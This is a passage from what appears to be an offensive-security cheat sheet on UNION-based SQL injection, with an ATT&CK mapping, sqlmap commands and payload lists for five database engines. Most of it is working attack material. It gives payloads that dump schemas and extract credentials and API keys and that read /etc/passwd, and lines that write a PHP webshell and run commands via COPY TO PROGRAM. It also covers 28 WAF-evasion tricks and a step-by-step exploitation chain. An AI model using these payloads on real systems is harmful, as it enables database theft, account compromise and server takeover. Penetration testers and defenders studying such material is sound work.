# [L5-07] HTTP/2 pseudo-header injection (WAFs often fail on HTTP/2 binary framing)
:path: /search?q=1+UNION+SELECT+1,2,3

# [L5-08] Chunked transfer encoding (split payload across chunks)
POST /search HTTP/1.1
Transfer-Encoding: chunked

7\r\nsearch=\r\n6\r\n1 UNI\r\n5\r\nON SE\r\n7\r\nLECT 1\r\n3\r\n,2,\r\n1\r\n3\r\n0\r\n\r\n

# [L5-09] WebSocket frame injection (most WAFs skip WebSocket inspection)
{"action":"search","query":"1 UNION SELECT 1,2,3"}
```

**Prototype Pollution to SQLi (Node.js ORMs, 2024):**

```javascript
// [L5-10] Pollute Object.prototype to inject UNION into ORM query builder
Object.prototype.where = {"1 UNION SELECT 1,2,3--": "1"};
// ORM incorporates polluted prototype into the SQL WHERE clause
```

---

## Tactics (MITRE ATT&CK)

| Tactic | Technique ID | Technique Name | How UNION SQLi Maps |
|--------|-------------|----------------|---------------------|
| Reconnaissance | T1595.002 | Active Scanning: Vulnerability Scanning | Column count probing, injection point discovery |
| Initial Access | T1190 | Exploit Public-Facing Application | Exploiting UNION SQLi in web application parameters |
| Collection | T1005 | Data from Local System | Extracting files via LOAD_FILE/pg_read_file through UNION |
| Collection | T1530 | Data from Cloud Storage Object | Extracting cloud credentials stored in database |
| Credential Access | T1552.001 | Unsecured Credentials: Credentials In Files | UNION + LOAD_FILE to read config files with DB passwords |
| Credential Access | T1110 | Brute Force | Extracting password hashes via UNION for offline cracking |
| Execution | T1059 | Command and Scripting Interpreter | UNION to RCE via xp_cmdshell, COPY TO PROGRAM, INTO OUTFILE |
| Privilege Escalation | T1078 | Valid Accounts | Using extracted admin credentials to access higher-privilege areas |
| Defense Evasion | T1027 | Obfuscated Files or Information | WAF bypass encoding, comment injection, case mutation |
| Exfiltration | T1048 | Exfiltration Over Alternative Protocol | UNION + DNS exfil (LOAD_FILE to UNC, UTL_HTTP, dblink) |

---

## Tools

### sqlmap -- Primary Automated Tool

sqlmap is the standard tool for automated UNION-based extraction. The `--technique=U` flag restricts testing to UNION queries only.

```bash
# [T01] Force UNION-only technique
sqlmap -u "http://target/page?id=1" --technique=U

# [T02] Specify column range to test (default 1-10, higher with --level)
sqlmap -u "http://target/page?id=1" --technique=U --union-cols 1-20

# [T03] Custom character instead of NULL for column probing
sqlmap -u "http://target/page?id=1" --technique=U --union-char 123

# [T04] Specify FROM table (required for Oracle: --union-from=DUAL)
sqlmap -u "http://target/page?id=1" --technique=U --union-from=DUAL

# [T05] Full UNION attack with all flags
sqlmap -u "http://target/page?id=1" \
  --technique=U \
  --union-cols 1-15 \
  --union-char 999 \
  --union-from=information_schema.tables \
  --threads 5

# [T06] UNION with WAF bypass tamper scripts
sqlmap -u "http://target/page?id=1" \
  --technique=U \
  --tamper=randomcase,space2comment,between

# [T07] UNION via POST data
sqlmap -u "http://target/page" --data="id=1&submit=true" --technique=U

# [T08] UNION via cookie injection
sqlmap -u "http://target/page" --cookie="id=1*" --technique=U --level=2

# [T09] Custom injection point marker
sqlmap -u "http://target/search?q=test*" --technique=U

# [T10] Dump specific table after UNION confirmation
sqlmap -u "http://target/page?id=1" --technique=U -D targetdb -T users --dump
```

**Key sqlmap tamper scripts for UNION bypass:**

| Tamper | Effect |
|--------|--------|
| `randomcase` | `uNiOn SeLeCt` |
| `space2comment` | `UNION/**/SELECT` |
| `between` | Replaces `=` with `NOT BETWEEN 0 AND` |
| `charencode` | URL-encodes characters |
| `chardoubleencode` | Double URL-encodes characters |
| `space2hash` | Replaces space with `#\n` (MySQL) |
| `space2mssqlblank` | Random whitespace characters (MSSQL) |
| `percentage` | Inserts `%` into keywords (IIS/ASP) |

### Other Tools

| Tool | Use Case |
|------|----------|
| **Burp Suite Intruder** | Manual UNION column counting with position-based payloads |
| **Burp Suite Repeater** | Iterative UNION payload crafting and response inspection |
| **Hackbar (browser extension)** | Quick payload encoding and injection in URL bar |
| **CyberChef** | Hex/URL/base64 encoding for quote-free and WAF bypass payloads |
| **Ghauri** | sqlmap alternative focused on WAF bypass for UNION/error-based |

---

## Payload Crafting

### Column Count Determination (10 payloads)

```sql
-- [CC-01] ORDER BY incremental (all DBs)
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
-- Continue until error reveals column count

-- [CC-02] UNION SELECT NULL incremental (all DBs)
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
-- Success = correct column count

-- [CC-03] Oracle UNION SELECT NULL with DUAL
' UNION SELECT NULL FROM DUAL--
' UNION SELECT NULL,NULL FROM DUAL--
' UNION SELECT NULL,NULL,NULL FROM DUAL--

-- [CC-04] MySQL comment terminators
' UNION SELECT NULL,NULL,NULL#
' UNION SELECT NULL,NULL,NULL-- -

-- [CC-05] GROUP BY alternative (all DBs)
' GROUP BY 1--
' GROUP BY 2--
' GROUP BY 3--

-- [CC-06] MySQL LIMIT INTO
1' LIMIT 1,1 INTO @--+
1' LIMIT 1,1 INTO @,@--+
1' LIMIT 1,1 INTO @,@,@--+

-- [CC-07] MSSQL HAVING error (reveals column names)
' HAVING 1=1--
' GROUP BY table.column1 HAVING 1=1--

-- [CC-08] Bulk ORDER BY (MySQL)
' ORDER BY 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20--

-- [CC-09] Integer marker test (all DBs)
' UNION SELECT 1,2,3,4,5--
-- Whichever number appears on the page = visible column position

-- [CC-10] Mixed type test
' UNION SELECT 'A','B',3,4,5--
-- Columns returning A/B are text; columns with type error are numeric
```

### Text Column Identification (10 payloads)

```sql
-- [TC-01] Single quote string per position (3-column example)
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--
' UNION SELECT NULL,NULL,'a'--

-- [TC-02] Oracle with DUAL
' UNION SELECT 'a',NULL,NULL FROM DUAL--
' UNION SELECT NULL,'a',NULL FROM DUAL--
' UNION SELECT NULL,NULL,'a' FROM DUAL--

-- [TC-03] Verify with known strings
' UNION SELECT 'GORGE_TEST','GORGE_TEST',NULL--

-- [TC-04] MySQL hash comment
' UNION SELECT 'a',NULL,NULL#

-- [TC-05] Integer plus string mix (4-column)
' UNION SELECT 1,'test',3,4--

-- [TC-06] Hex string instead of quoted (WAF bypass)
' UNION SELECT 0x474f524745,NULL,NULL--
-- 0x474f524745 = 'GORGE'

-- [TC-07] CHAR function (no quotes needed)
' UNION SELECT CHAR(71,79,82,71,69),NULL,NULL--

-- [TC-08] PostgreSQL type cast
' UNION SELECT NULL::text,'test'::text,NULL::int--

-- [TC-09] MSSQL CAST
' UNION SELECT CAST('test' AS VARCHAR(100)),NULL,NULL--

-- [TC-10] Force empty original result + string marker
-1' UNION SELECT 'VISIBLE_COL1','VISIBLE_COL2','VISIBLE_COL3'--
```

### MySQL Extraction (15 payloads)

```sql
-- [MY-01] Version, user, database in one shot
' UNION SELECT database(),user(),version()--

-- [MY-02] System variables
' UNION SELECT @@datadir,@@hostname,@@port--

-- [MY-03] List all databases
' UNION SELECT GROUP_CONCAT(schema_name),NULL FROM information_schema.schemata--

-- [MY-04] List all databases with hex separators (quote-free)
' UNION SELECT GROUP_CONCAT(0x7c,schema_name,0x7c),NULL FROM information_schema.schemata--

-- [MY-05] List tables in current database
' UNION SELECT GROUP_CONCAT(table_name),NULL FROM information_schema.tables WHERE table_schema=database()--

-- [MY-06] List tables with hex-encoded db name (no quotes)
' UNION SELECT GROUP_CONCAT(table_name),NULL FROM information_schema.tables WHERE table_schema=0x7461726765746462--

-- [MY-07] List columns for target table
' UNION SELECT GROUP_CONCAT(column_name),NULL FROM information_schema.columns WHERE table_name='users'--

-- [MY-08] Extract credentials with line separators
' UNION SELECT GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a),NULL FROM users--

-- [MY-09] Row-by-row extraction
' UNION SELECT username,password FROM users LIMIT 0,1--
' UNION SELECT username,password FROM users LIMIT 1,1--

-- [MY-10] Read file from disk
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL--

-- [MY-11] Read file with hex path (quote-free)
' UNION SELECT LOAD_FILE(0x2f6574632f706173737764),NULL--

-- [MY-12] Write webshell
' UNION SELECT '<?php system($_GET["c"]); ?>',NULL INTO OUTFILE '/var/www/html/shell.php'--

-- [MY-13] Alternative schema source (WAF bypass for information_schema)
' UNION SELECT table_name,NULL FROM mysql.innodb_table_stats WHERE database_name=database()--

-- [MY-14] JSON aggregation (MySQL 5.7+)
' UNION SELECT JSON_ARRAYAGG(CONCAT(table_name)),NULL FROM information_schema.tables WHERE table_schema=database()--

-- [MY-15] Full schema.table.column dump
' UNION SELECT GROUP_CONCAT(table_schema,0x2e,table_name,0x2e,column_name SEPARATOR 0x0a),NULL FROM information_schema.columns--
```

### PostgreSQL Extraction (15 payloads)

```sql
-- [PG-01] Version, database, user
' UNION SELECT version(),current_database(),current_user--

-- [PG-02] List all databases
' UNION SELECT STRING_AGG(datname,','),NULL,NULL FROM pg_database--

-- [PG-03] List schemas
' UNION SELECT STRING_AGG(schema_name,','),NULL FROM information_schema.schemata--

-- [PG-04] List tables via information_schema
' UNION SELECT STRING_AGG(table_name,','),NULL FROM information_schema.tables WHERE table_schema='public'--

-- [PG-05] List tables via pg_tables
' UNION SELECT STRING_AGG(tablename,','),NULL FROM pg_tables WHERE schemaname='public'--

-- [PG-06] List columns with data types
' UNION SELECT STRING_AGG(column_name||':'||data_type,','),NULL FROM information_schema.columns WHERE table_name='users'--

-- [PG-07] Extract credentials
' UNION SELECT username||':'||password,NULL FROM users--

-- [PG-08] Aggregate all rows
' UNION SELECT STRING_AGG(username||':'||password, E'\n'),NULL FROM users--

-- [PG-09] Array aggregation
' UNION SELECT array_to_string(array_agg(username||':'||password), E'\n'),NULL FROM users--

-- [PG-10] Read file (superuser)
' UNION SELECT pg_read_file('/etc/passwd',0,1000),NULL--

-- [PG-11] Read binary file as base64
' UNION SELECT encode(pg_read_binary_file('/etc/passwd'),'base64'),NULL--

-- [PG-12] Dollar-quoted strings (avoid single quotes)
' UNION SELECT $$test$$,NULL--

-- [PG-13] Database size fingerprint
' UNION SELECT pg_database_size(current_database())::text,NULL--

-- [PG-14] pg_catalog enumeration (bypasses information_schema blocks)
' UNION SELECT STRING_AGG(attname,','),NULL FROM pg_catalog.pg_attribute a JOIN pg_catalog.pg_class c ON a.attrelid=c.oid WHERE c.relname='users' AND a.attnum > 0--

-- [PG-15] Session info
' UNION SELECT session_user||':'||inet_client_addr()::text,NULL--
```

### MSSQL Extraction (15 payloads)

```sql
-- [MS-01] Version, database, user
' UNION SELECT @@version,db_name(),system_user--

-- [MS-02] Hostname and login info
' UNION SELECT host_name(),original_login(),session_user--

-- [MS-03] List databases (legacy)
' UNION SELECT name,NULL FROM master..sysdatabases--

-- [MS-04] List databases by index
' UNION SELECT DB_NAME(0),NULL--
' UNION SELECT DB_NAME(1),NULL--

-- [MS-05] Aggregate database names (2017+)
' UNION SELECT STRING_AGG(name,','),NULL FROM master.sys.databases--

-- [MS-06] List tables via sysobjects
' UNION SELECT name,NULL FROM sysobjects WHERE xtype='U'--

-- [MS-07] List tables via information_schema
' UNION SELECT table_name,NULL FROM information_schema.tables--

-- [MS-08] List columns via syscolumns
' UNION SELECT name,NULL FROM syscolumns WHERE id=OBJECT_ID('users')--

-- [MS-09] Column name by index
' UNION SELECT COL_NAME(OBJECT_ID('users'),1),NULL--
' UNION SELECT COL_NAME(OBJECT_ID('users'),2),NULL--

-- [MS-10] Extract credentials
' UNION SELECT username+':'+password,NULL FROM users--

-- [MS-11] CAST for type conversion
' UNION SELECT CAST(password AS VARCHAR(MAX)),NULL FROM users WHERE username='admin'--

-- [MS-12] FOR XML PATH aggregation (all versions)
' UNION SELECT STUFF((SELECT ','+username+':'+password FROM users FOR XML PATH('')),1,1,''),NULL--

-- [MS-13] STRING_AGG aggregation (2017+)
' UNION SELECT STRING_AGG(username+':'+password,CHAR(10)),NULL FROM users--

-- [MS-14] Read file via OPENROWSET
' UNION SELECT (SELECT x FROM OPENROWSET(BULK 'C:\Windows\win.ini',SINGLE_CLOB) R(x)),NULL--

-- [MS-15] Linked server enumeration
' UNION SELECT STRING_AGG(name,','),NULL FROM sys.servers--
```

### Oracle Extraction (15 payloads)

```sql
-- [OR-01] Version detection
' UNION SELECT banner,NULL FROM v$version WHERE ROWNUM=1--

-- [OR-02] Current user
' UNION SELECT user,NULL FROM dual--

-- [OR-03] Database name
' UNION SELECT name,NULL FROM v$database--

-- [OR-04] List all schema owners
' UNION SELECT DISTINCT owner,NULL FROM all_tables--

-- [OR-05] List all tables
' UNION SELECT table_name,NULL FROM all_tables--

-- [OR-06] List tables for specific owner
' UNION SELECT table_name,NULL FROM all_tables WHERE owner='TARGETSCHEMA'--

-- [OR-07] Find tables with password columns
' UNION SELECT owner||'.'||table_name,NULL FROM all_tab_columns WHERE column_name LIKE '%PASS%'--

-- [OR-08] List columns for target table
' UNION SELECT column_name,data_type FROM all_tab_columns WHERE table_name='USERS'--

-- [OR-09] Extract credentials with concatenation
' UNION SELECT username||':'||password,NULL FROM users--

-- [OR-10] Extract with CHR separator (no quoted delimiter)
' UNION SELECT username||CHR(58)||password,NULL FROM users--

-- [OR-11] LISTAGG aggregation (11g+)
' UNION SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name),NULL FROM all_tables WHERE owner=USER--

-- [OR-12] XMLAGG aggregation (all versions, no length limit)
' UNION SELECT rtrim(xmlagg(xmlelement(e,table_name||',')).extract('//text()'),','),NULL FROM all_tables--

-- [OR-13] Paginated extraction via ROWNUM
' UNION SELECT username,NULL FROM (SELECT ROWNUM r,username FROM all_users ORDER BY username) WHERE r=1--

-- [OR-14] All user privileges
' UNION SELECT LISTAGG(privilege,',') WITHIN GROUP (ORDER BY privilege),NULL FROM session_privs--

-- [OR-15] Read file via HTTPURITYPE
' UNION SELECT HTTPURITYPE('file:///etc/passwd').getclob(),NULL FROM DUAL--
```

### SQLite Extraction (10 payloads)

```sql
-- [SL-01] Version
' UNION SELECT sqlite_version(),NULL--

-- [SL-02] List all tables
' UNION SELECT group_concat(tbl_name),NULL FROM sqlite_master WHERE type='table'--

-- [SL-03] List tables excluding system
' UNION SELECT group_concat(tbl_name),NULL FROM sqlite_master WHERE type='table' AND tbl_name NOT LIKE 'sqlite_%'--

-- [SL-04] Get CREATE TABLE statements (reveals columns)
' UNION SELECT sql,NULL FROM sqlite_master WHERE type='table' AND tbl_name='users'--

-- [SL-05] All CREATE statements aggregated
' UNION SELECT group_concat(sql,char(10)),NULL FROM sqlite_master WHERE type='table'--

-- [SL-06] Column names via PRAGMA
' UNION SELECT group_concat(name),NULL FROM pragma_table_info('users')--

-- [SL-07] Extract credentials
' UNION SELECT username||':'||password,NULL FROM users--

-- [SL-08] Aggregate all rows
' UNION SELECT group_concat(username||':'||password,char(10)),NULL FROM users--

-- [SL-09] Using sqlite_schema (3.33+)
' UNION SELECT group_concat(tbl_name),NULL FROM sqlite_schema WHERE type='table'--

-- [SL-10] JSON schema dump (3.38+)
' UNION SELECT JSON_GROUP_ARRAY(JSON_OBJECT('table',tbl_name,'schema',sql)),NULL FROM sqlite_master WHERE type='table'--
```

### WAF Evasion (28 payloads)

```sql
-- [WF-01] Inline comment insertion
UN/**/ION SEL/**/ECT 1,2,3

-- [WF-02] MySQL version-conditional comments
/*!50000UNION*/ /*!50000SELECT*/ 1,2,3

-- [WF-03] Version 0 (always execute)
/*!00000UNION*/ /*!00000SELECT*/ 1,2,3

-- [WF-04] Case variation
uNiOn SeLeCt 1,2,3

-- [WF-05] Tab whitespace (%09)
UNION%09SELECT%091,2,3

-- [WF-06] Newline whitespace (%0a)
UNION%0ASELECT%0A1,2,3

-- [WF-07] Carriage return (%0d)
UNION%0DSELECT%0D1,2,3

-- [WF-08] Non-breaking space (%a0, MySQL-specific)
UNION%A0SELECT%A01,2,3

-- [WF-09] Parentheses as separators (no spaces)
UNION(SELECT(1),(2),(3))

-- [WF-10] Scientific notation space bypass (MySQL)
0e0UNION SELECT 1,2,3
1.0UNION SELECT 1,2,3

-- [WF-11] Keyword doubling (strips once -> valid SQL)
UNUNIONION SESELECTLECT 1,2,3

-- [WF-12] Partial URL encoding
%55nion %53elect 1,2,3

-- [WF-13] Double URL encoding
%2555NION %2553ELECT 1,2,3

-- [WF-14] Hex-encoded strings (no quotes)
UNION SELECT 0x61646d696e,0x70617373776f7264

-- [WF-15] DISTINCT/ALL between UNION and SELECT
' UNION DISTINCT SELECT 1,2,3--
' UNION ALL SELECT 1,2,3--

-- [WF-16] Hash comment + newline (MySQL)
UNION%23foo%0ASELECT 1,2,3

-- [WF-17] Comment-as-space with long padding
UNION/*AAAAAAAAAAAAAAAAAAAAA*/SELECT 1,2,3

-- [WF-18] JSON tautology prefix (Claroty bypass)
' OR JSON_EXTRACT('{"a":1}','$.a')=1 UNION SELECT 1,2,3 --

-- [WF-19] XML entity encoding (in XML/SOAP contexts)
&#x55;NION &#x53;ELECT 1,2,3

-- [WF-20] Unicode fullwidth characters
%EF%BC%B5NION %EF%BC%B3ELECT 1,2,3

-- [WF-21] Wide byte injection (GBK charset)
%bf' UNION SELECT 1,2,3--

-- [WF-22] HTTP parameter pollution (split payload)
?id=1 UNION/*&id=*/SELECT 1,2,3

-- [WF-23] Chunked transfer encoding (split across chunks)
-- Send payload split across Transfer-Encoding: chunked body

-- [WF-24] Multipart/form-data boundary abuse
-- Embed payload in multipart boundary with long/unusual boundary string

-- [WF-25] Buffer overflow the WAF (8KB+ junk prefix)
?junk=AAAA...(8000 chars)...&id=1 UNION SELECT 1,2,3

-- [WF-26] IIS/ASP character contamination
id=10 a%nd 1=0/(se%lect top 1 ta%ble_name fr%om info%rmation_schema.tables)

-- [WF-27] Content-Type confusion
-- Send as text/plain instead of application/x-www-form-urlencoded

-- [WF-28] HTTP method change (PUT/PATCH instead of GET/POST)
-- Some WAFs only inspect GET/POST bodies
```

### DIOS Payloads (5 -- one per database)

```sql
-- [DIOS-01] MySQL DIOS
' UNION SELECT 1,(SELECT GROUP_CONCAT(CONCAT_WS(0x3a3a,table_schema,table_name,column_name) SEPARATOR 0x3c62723e) FROM information_schema.columns WHERE table_schema!=0x696E666F726D6174696F6E5F736368656D61),3--

-- [DIOS-02] PostgreSQL DIOS
' UNION SELECT NULL,(SELECT STRING_AGG(table_schema||'.'||table_name||'.'||column_name,E'\n') FROM information_schema.columns WHERE table_schema NOT IN ('pg_catalog','information_schema')),NULL--

-- [DIOS-03] MSSQL DIOS
' UNION SELECT NULL,(SELECT STUFF((SELECT CHAR(10)+TABLE_SCHEMA+'.'+TABLE_NAME+'.'+COLUMN_NAME FROM INFORMATION_SCHEMA.COLUMNS FOR XML PATH('')),1,1,'')),NULL--

-- [DIOS-04] Oracle DIOS
' UNION SELECT NULL,(SELECT LISTAGG(owner||'.'||table_name||'.'||column_name,CHR(10)) WITHIN GROUP(ORDER BY owner,table_name) FROM all_tab_columns WHERE owner NOT IN ('SYS','SYSTEM')),NULL FROM DUAL--

-- [DIOS-05] SQLite DIOS
' UNION SELECT 1,(SELECT GROUP_CONCAT(sql,CHAR(10)||CHAR(10)) FROM sqlite_master WHERE type='table'),3--
```

### Comma-Free and Column-Name-Free (5 payloads)

```sql
-- [CF-01] Comma-free UNION via JOIN (3 columns)
' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c--

-- [CF-02] Comma-free data extraction
' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())b JOIN (SELECT 3)c--

-- [CF-03] Column-name-free: self-JOIN error enumeration (MySQL)
' UNION SELECT * FROM (SELECT * FROM users JOIN users b)a--

-- [CF-04] Column-name-free: backtick positional extraction (MySQL)
' UNION SELECT 1,(SELECT `3` FROM (SELECT 1,2,3,4 UNION SELECT * FROM users)x LIMIT 1,1),3--

-- [CF-05] Comma-free LIMIT (OFFSET syntax)
' UNION SELECT username FROM users LIMIT 1 OFFSET 0--
```

---

## Exploitation

### 10-Step UNION Extraction Chain

**Step 1: Confirm injection point.**

```
/products?category=Gifts'          --> error confirms injection
/products?category=Gifts' AND '1'='1  --> normal page confirms string context
```

**Step 2: Determine column count.**

```sql
' ORDER BY 1-- -         -- OK
' ORDER BY 2-- -         -- OK
' ORDER BY 3-- -         -- OK
' ORDER BY 4-- -         -- ERROR -> 3 columns
```

**Step 3: Identify visible text columns.**

```sql
' UNION SELECT 'AAA','BBB','CCC'-- -
-- 'BBB' appears on page -> column 2 is visible
```

**Step 4: Fingerprint the database.**

```sql
' UNION SELECT NULL,version(),NULL-- -
-- Response: "PostgreSQL 14.2 on x86_64-pc-linux-gnu"
```

**Step 5: List all databases.**

```sql
' UNION SELECT NULL,STRING_AGG(datname,','),NULL FROM pg_database-- -
-- Response: "postgres,targetapp,template0,template1"
```

**Step 6: List tables in target database.**

```sql
' UNION SELECT NULL,STRING_AGG(table_name,','),NULL FROM information_schema.tables WHERE table_schema='public'-- -
-- Response: "users,orders,sessions,products,api_keys"
```

**Step 7: List columns in target table.**

```sql
' UNION SELECT NULL,STRING_AGG(column_name,','),NULL FROM information_schema.columns WHERE table_name='users'-- -
-- Response: "id,username,password,email,role,created_at"
```

**Step 8: Extract credentials.**

```sql
' UNION SELECT NULL,STRING_AGG(username||':'||password, E'\n'),NULL FROM users-- -
-- Response:
-- admin:$2b$12$LJ3m4ys3...
-- john:$2b$12$Kp9x8zB...
-- alice:$2b$12$Nm3q7wR...
```

**Step 9: Extract high-value targets (API keys, session tokens).**

```sql
' UNION SELECT NULL,STRING_AGG(key_name||':'||key_value, E'\n'),NULL FROM api_keys-- -
```

**Step 10: Escalate if privileges allow.**

```sql
-- Attempt file read (requires superuser or pg_read_server_files)
' UNION SELECT NULL,pg_read_file('/etc/passwd'),NULL-- -

-- Attempt RCE (requires superuser)
'; COPY (SELECT '') TO PROGRAM 'id > /tmp/output';-- -
```

---

## Post-Exploitation

### DIOS for Complete Schema Acquisition

After confirming UNION injection, deploy the appropriate DIOS payload to retrieve the full database schema in a single request. See the DIOS subsection under Level 4 Techniques for per-database payloads.

### File Read Per Database

| Database | Function | Requirement | Payload |
|----------|----------|-------------|---------|
| MySQL | `LOAD_FILE()` | FILE privilege, secure_file_priv allows | `UNION SELECT LOAD_FILE('/etc/passwd'),NULL--` |
| MySQL | `LOAD_FILE()` hex path | FILE privilege | `UNION SELECT LOAD_FILE(0x2f6574632f706173737764),NULL--` |
| PostgreSQL | `pg_read_file()` | Superuser or pg_read_server_files | `UNION SELECT pg_read_file('/etc/passwd'),NULL--` |
| PostgreSQL | `lo_import()+lo_get()` | CREATE privilege | `UNION SELECT lo_get(lo_import('/etc/passwd'))::text,NULL--` |
| MSSQL | `OPENROWSET BULK` | Ad hoc distributed queries enabled | `UNION SELECT (SELECT x FROM OPENROWSET(BULK 'C:\Windows\win.ini',SINGLE_CLOB) R(x)),NULL--` |
| Oracle | `HTTPURITYPE` | Network access | `UNION SELECT HTTPURITYPE('file:///etc/passwd').getclob(),NULL FROM DUAL--` |
| Oracle | `XMLType XXE` | XML processing | `UNION SELECT EXTRACTVALUE(XMLType('<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'),'/r'),NULL FROM DUAL--` |

### File Write Per Database

| Database | Method | Requirement | Payload |
|----------|--------|-------------|---------|
| MySQL | `INTO OUTFILE` | FILE privilege, writable path | `UNION SELECT 'shell',NULL INTO OUTFILE '/var/www/html/shell.php'--` |
| MySQL | `INTO DUMPFILE` | FILE privilege | `UNION SELECT 0x3C3F706870...,NULL INTO DUMPFILE '/path/shell.php'--` |
| PostgreSQL | `COPY TO` | Superuser | `COPY (SELECT 'shell') TO '/var/www/html/shell.php'` |
| PostgreSQL | Large objects | CREATE privilege | `lo_export(lo_from_bytea(0,decode('payload','base64')),'/path/shell.php')` |
| MSSQL | `xp_cmdshell` echo | Sysadmin | `EXEC xp_cmdshell 'echo shell > C:\inetpub\wwwroot\shell.aspx'` |
| Oracle | UTL_FILE | Directory object access | Via PL/SQL block with UTL_FILE.FOPEN/PUT_LINE/FCLOSE |

### RCE Chains Per Database

| Database | Primary RCE Method | Requirements |
|----------|-------------------|--------------|
| MySQL | INTO OUTFILE webshell + HTTP request | FILE privilege + web root write access |
| MySQL | UDF (User-Defined Function) injection | FILE privilege + plugin directory write |
| PostgreSQL | `COPY TO PROGRAM` | Superuser or pg_execute_server_program (PG 9.3+) |
| PostgreSQL | PL/Python `subprocess` | plpython3u extension installed |
| MSSQL | `xp_cmdshell` | Sysadmin role (can be enabled if disabled) |
| MSSQL | OLE Automation `sp_OACreate` | OLE Automation Procedures enabled |
| MSSQL | SQL Agent Jobs | msdb permissions |
| Oracle | `DBMS_SCHEDULER` | CREATE JOB privilege |
| Oracle | `DBMS_JAVA_TEST.FUNCALL` | Java installed in DB |
| SQLite | `load_extension()` | enable_load_extension enabled (disabled by default) |
| SQLite | ATTACH DATABASE webshell | Write access to web root path |

---

## Detection Evasion

### 28 WAF Bypass Techniques

The following techniques are ordered from most commonly effective to most situational:

**1. Inline Comment Insertion.** Break keyword signatures by inserting `/**/` inside keywords. `UN/**/ION SEL/**/ECT` -- SQL engines strip comments, WAFs see non-matching tokens.

**2. MySQL Conditional Comments.** `/*!50000UNION*/ /*!50000SELECT*/` -- MySQL executes code inside version-conditional comments if the server version is >= N. WAFs do not parse these.

**3. Case Variation.** `uNiOn SeLeCt` -- SQL keywords are case-insensitive. WAFs with exact-case matching miss mixed-case payloads. Automated via sqlmap `randomcase` tamper.

**4. Whitespace Alternatives.** Replace spaces with tab (`%09`), newline (`%0A`), carriage return (`%0D`), vertical tab (`%0B`), form feed (`%0C`), or non-breaking space (`%A0`, MySQL). Naive filters check for `0x20` only.

**5. Comments as Space Replacements.** `UNION/**/SELECT/**/1,2,3` -- the comment is treated as whitespace by the SQL engine. Automated via sqlmap `space2comment` tamper.

**6. Scientific Notation (MySQL).** `0e0UNION SELECT 1,2,3` -- MySQL parses `0e0` as a complete numeric token and `UNION` as the next keyword. No space needed. WAFs see a single unknown token.

**7. Parentheses as Separators.** `UNION(SELECT(1),(2),(3))` -- MySQL allows parentheses to separate keywords without spaces. No whitespace appears in the payload.

**8. URL Encoding.** `%55nion %53elect` -- encode individual characters within keywords. WAFs matching plaintext miss partially encoded payloads.

**9. Double URL Encoding.** `%2555NION %2553ELECT` -- app server decodes twice, WAF decodes once. Effective on IIS+ASP.NET and Apache mod_rewrite+PHP stacks.

**10. Keyword Doubling.** `UNUNIONION SESELECTLECT` -- if WAF strips keywords once, the remainder forms valid SQL. Effective against single-pass filter implementations.

**11. JSON Tautology (Claroty Team82).** `' OR JSON_EXTRACT('{"a":1}','$.a')=1 UNION SELECT` -- exploits WAFs lacking JSON-in-SQL parsing. Bypassed all major WAFs until late 2022. Self-hosted WAFs remain vulnerable.

**12. DISTINCT/ALL Keywords.** `UNION DISTINCT SELECT` or `UNION ALL SELECT` -- inserts valid SQL keywords between UNION and SELECT, breaking "UNION SELECT" exact-match signatures.

**13. Hex-Encoded Strings.** `0x61646d696e` instead of `'admin'` -- avoids single quotes entirely. Works in MySQL and some PostgreSQL contexts.

**14. XML Entity Encoding.** `&#x55;NION &#x53;ELECT` -- the XML parser decodes entities before SQL execution, but the WAF inspects raw XML and misses the keywords.

**15. Comma-Free JOIN Technique.** `UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b` -- avoids commas in the UNION clause. Bypasses comma-blocking WAFs.

**16. Unicode Fullwidth Characters.** Fullwidth `U` (U+FF35) and `S` (U+FF33) -- application normalizes to ASCII before SQL execution, WAF sees Unicode and skips.

**17. Wide Byte Injection (GBK Charset).** `%bf'` -- on GBK-encoded connections, the backslash from escape function combines with `%bf` to form a valid multi-byte character, leaving the quote unescaped.

**18. HTTP Parameter Pollution.** `?id=1 UNION/*&id=*/SELECT 1,2,3` -- WAF evaluates each parameter individually; backend concatenates them into a valid UNION.

**19. Hash Comment + Newline (MySQL).** `UNION%23foo%0ASELECT` -- `#` starts a comment, `%0A` (newline) ends it. The next line contains SELECT.

**20. Chunked Transfer Encoding.** Split the payload across HTTP chunks so no single chunk contains `UNION SELECT`.

**21. Multipart Boundary Abuse.** Unusual boundary strings, duplicate Content-Disposition headers, and mixed-case boundaries confuse WAF multipart parsers.

**22. Buffer Overflow the WAF.** Prepend 8KB+ of junk data. WAFs with size limits inspect only the first N bytes, missing the payload at the end.

**23. Content-Type Confusion.** Send as `text/plain` instead of `application/x-www-form-urlencoded`. Some WAFs only inspect recognized content types.

**24. HTTP Method Change.** Use PUT or PATCH instead of GET/POST. Some WAFs only inspect GET and POST request bodies.

**25. IIS/ASP Character Contamination.** `se%lect` -- IIS strips `%` from non-hex sequences, producing `select`. WAF sees `se%lect` and does not match.

**26. HTTP/2 Pseudo-Header Injection.** WAFs downgrading HTTP/2 to HTTP/1.1 for inspection may lose or misparse headers containing the payload.

**27. GraphQL Batch Query Smuggling.** Embed the UNION payload in the second element of a GraphQL batch array. WAFs inspecting only the first query miss subsequent elements.

**28. WebSocket Frame Injection.** Most WAFs do not perform deep inspection of WebSocket frame payloads. If the backend SQL query is driven by WebSocket messages, the UNION payload escapes WAF scrutiny.

---

## Variations and Edge Cases

### UNION ALL vs UNION DISTINCT

`UNION` (without ALL) removes duplicate rows, requiring a sort/dedup operation. If the attacker's injected data happens to match an existing row, it is silently dropped. `UNION ALL` keeps all rows and is faster. Always prefer `UNION ALL SELECT` for injection.

```sql
-- Safe: keeps all injected rows
' UNION ALL SELECT username,password FROM users--

-- Risky: may drop injected rows matching existing data
' UNION SELECT username,password FROM users--
```

### NULL Padding When NULL Is Blocked

When a WAF blocks the `NULL` keyword:

